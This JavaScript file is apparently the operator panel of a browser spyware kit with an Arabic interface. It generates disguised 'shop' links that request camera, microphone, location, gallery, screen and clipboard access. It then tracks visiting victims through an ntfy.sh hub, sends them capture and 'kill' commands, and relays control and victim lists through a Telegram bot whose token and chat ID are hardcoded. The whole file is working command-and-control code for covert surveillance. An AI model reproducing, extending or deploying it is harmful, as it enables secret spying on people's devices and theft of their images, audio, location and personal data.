const HUB='https://ntfy.sh/venice_lamsa_7f3c91ab2e5d';
const TOKEN='9109612705:AAFKY7WiAOTzdSAFBWYwS0dRQQljbmx7vNk';
const CHATID='770824207';
const SHOP=new URL('../shop/',location.href).href;
const $=i=>document.getElementById(i);
const FEATS=[['info','معلومات'],['cmd','أوامر'],['auto','إرسال مستمر'],['clipboard','حافظة'],['camFront','صورة أمامية'],['camBack','صورة خلفية'],['videoFront','فيديو أمامي'],['videoBack','فيديو خلفي'],['audio','صوت'],['loc','موقع'],['watch','تتبع'],['gallery','استوديو'],['screen','شاشة'],['devices','أجهزة'],['burstFront','سلسلة']];
const DEFON=['info','cmd','auto'];
function log(h){$('log').innerHTML='<div>'+h+'</div>'+$('log').innerHTML;}
function toast2(m){$('st').textContent=m;setTimeout(()=>$('st').textContent='',3000);}
$('k').value=TOKEN;$('c').value=CHATID;$('b').value=SHOP;
$('ch').innerHTML=FEATS.map(f=>'<span class="chip '+(DEFON.includes(f[0])?'on':'')+'" data-v="'+f[0]+'">'+f[1]+'</span>').join('');
$('ch').onclick=e=>{const c=e.target.closest('.chip');if(c)c.classList.toggle('on');};
const enc=o=>btoa(JSON.stringify(o)).replace(/\+/g,'-').replace(/\//g,'_').replace(/=+$/,'');
function base(){let v=$('b').value.trim()||SHOP;if(!/^https?:\/\//i.test(v))v='https://'+v;return v.replace(/[?#].*/,'').replace(/\/?$/,'/');}
function creds(){const k=$('k').value.trim(),c=$('c').value.trim();
if(!/^\d{5,}:[A-Za-z0-9_-]{20,}$/.test(k)){toast2('توكن غير صالح');return null;}
if(!/^-?\d{5,}$/.test(c)){toast2('Chat ID غير صالح');return null;}return {k:k,c:c};}
function setLink(u){$('lnk').textContent=u;}
$('gen').onclick=()=>{
const cr=creds();if(!cr)return;
const f=[...document.querySelectorAll('.chip.on')].map(x=>x.dataset.v).join(',');
if(!f)return toast2('اختر ميزة');
setLink(base()+'?o='+encodeURIComponent(enc({c:cr.c,k:cr.k,f:f,n:$('n').value,i:$('i').value})));
toast2('تم إنشاء الرابط');};
$('clr').onclick=()=>{setLink(base());toast2('رابط نظيف');};
$('cp').onclick=async()=>{const t=$('lnk').textContent;if(!t||t==='—')return toast2('أنشئ رابطًا أولًا');try{await navigator.clipboard.writeText(t);toast2('تم النسخ');}catch(e){toast2('انسخ يدويًا');}};
$('op').onclick=()=>{const u=$('lnk').textContent;if(u&&u!=='—')window.open(u,'_blank');};
$('gid').onclick=async()=>{
const k=$('k').value.trim();if(!k)return toast2('ضع التوكن');
try{const r=await fetch('https://api.telegram.org/bot'+k+'/getUpdates?limit=20');const j=await r.json();
const m=(j.result||[]).map(u=>u.message).filter(Boolean).pop();
if(!m)return toast2('أرسل /start للبوت أولًا');
$('c').value=m.chat.id;toast2('تم الجلب');}catch(e){toast2('فشل الاتصال');}};
const users=new Map();let sel=null,since='all';
async function pub(o){try{await fetch(HUB,{method:'POST',body:JSON.stringify(o),headers:{'X-Cache':'no'}});}catch(e){}}
async function poll(){
try{
const r=await fetch(HUB+'/json?poll=1&since='+encodeURIComponent(since),{cache:'no-store'});
if(r.ok){const txt=await r.text();
for(const line of txt.split('\n')){if(!line.trim())continue;let m;try{m=JSON.parse(line);}catch(e){continue;}
since=m.id;let d;try{d=JSON.parse(m.message);}catch(e){continue;}
if(d.t==='hi'||d.t==='hb'){
const u=users.get(d.sid)||{sid:d.sid};Object.assign(u,d,{ts:Date.now()});users.set(d.sid,u);
if(d.t==='hi')log('<b>زيارة</b> '+d.sid+' — '+(d.ctry||'')+' '+(d.dev||''));
render();}
else if(d.t==='msg')log('<b>رسالة</b> '+d.sid+': '+d.text);}
}}catch(e){}
setTimeout(poll,2500);
}
poll();
function render(){
const list=[...users.values()].sort((a,b)=>b.ts-a.ts).slice(0,60);
$('cnt').textContent=list.length;
if(!list.length)return;
$('users').innerHTML=list.map(u=>{
const on=Date.now()-u.ts<70000;
return '<div class="u '+(sel===u.sid?'sel':'')+'" data-s="'+u.sid+'">'+
'<div class="uh"><span class="d '+(on?'on':'')+'"></span><b>'+u.sid+'</b><span class="sp"></span><small>'+(on?'نشط':'خامل')+' · '+new Date(u.ts).toLocaleTimeString('ar-EG')+'</small></div>'+
'<div class="um">'+(u.dev||'?')+' · '+(u.ctry||'?')+' · '+(u.ip||'?')+(u.back?' · عائد':'')+'</div>'+
'<div class="acts">'+
'<button data-a="p">📸</button><button data-a="pb">🖼️</button><button data-a="v">🎥</button><button data-a="a">🎤</button>'+
'<button data-a="loc">📍</button><button data-a="watch">📡</button><button data-a="gal">🗂️</button><button data-a="dev">🎛️</button>'+
'<button data-a="auto">🔁</button><button data-a="autooff">⏸️</button><button data-a="screen">🖥️</button><button data-a="clip">📋</button>'+
'</div></div>';}).join('');
}
setInterval(render,3000);
$('users').onclick=e=>{
const u=e.target.closest('.u');const b=e.target.closest('button');
if(b&&u){cmd(u.dataset.s,b.dataset.a);return;}
if(u){sel=u.dataset.s;render();log('تحديد '+sel);}};
async function cmd(sid,c){if(!sid)return toast2('اختر مستخدمًا');await pub({t:'cmd',sid:sid,c:c});log('<b>→</b> '+sid+' : '+c);}
$('sayBtn').onclick=async()=>{
const t=$('say').value.trim();if(!t)return;
if(!sel)return toast2('اختر مستخدمًا');
await pub({t:'say',sid:sel,text:t});$('say').value='';log('<b>→</b> رسالة لـ '+sel);};
$('stopAll').onclick=()=>{users.forEach(u=>pub({t:'cmd',sid:u.sid,c:'stop'}));log('<i>إيقاف الكل</i>');};
$('killSel').onclick=()=>{if(!sel)return toast2('اختر مستخدمًا');cmd(sel,'kill');};
$('tgl').onclick=async()=>{
const cr=creds();if(!cr)return;
const list=[...users.values()].sort((a,b)=>b.ts-a.ts).slice(0,25);
if(!list.length)return toast2('لا يوجد مستخدمون');
const txt='👥 المستخدمون النشطون\n\n'+list.map(u=>'🆔 '+u.sid+'\n'+u.dev+' · '+u.ctry+' · '+u.ip+'\n/p '+u.sid).join('\n\n');
const f=new FormData();f.append('chat_id',cr.c);f.append('text',txt);
await fetch('https://api.telegram.org/bot'+cr.k+'/sendMessage',{method:'POST',body:f});
toast2('أُرسلت القائمة');};
let off=0,brg=false;
async function bridge(){
if(!brg)return;
const k=$('k').value.trim(),c=$('c').value.trim();
if(k&&c){
try{
const r=await fetch('https://api.telegram.org/bot'+k+'/getUpdates?timeout=0&limit=10&offset='+off);
const j=await r.json();
if(j.ok)for(const u of j.result){
off=u.update_id+1;
const txt=((u.message&&u.message.text)||'').trim();
if(!txt.startsWith('/'))continue;
const parts=txt.split(/\s+/);const c2=parts[0].slice(1).toLowerCase();const sid=parts[1]||sel;
if(c2==='say'){await pub({t:'say',sid:sid,text:parts.slice(2).join(' ')});log('<b>→</b> say '+sid);}
else if(c2==='users'){$('tgl').click();}
else if(sid){await cmd(sid,c2);}
}}catch(e){}
}
setTimeout(bridge,3000);
}
$('brg').onclick=()=>{
brg=!brg;
$('brg').textContent=brg?'إيقاف الجسر':'تشغيل جسر تلجرام';
$('brg').className='btn '+(brg?'r':'g');
log(brg?'<b>الجسر يعمل</b>':'<i>الجسر متوقف</i>');
if(brg)bridge();};
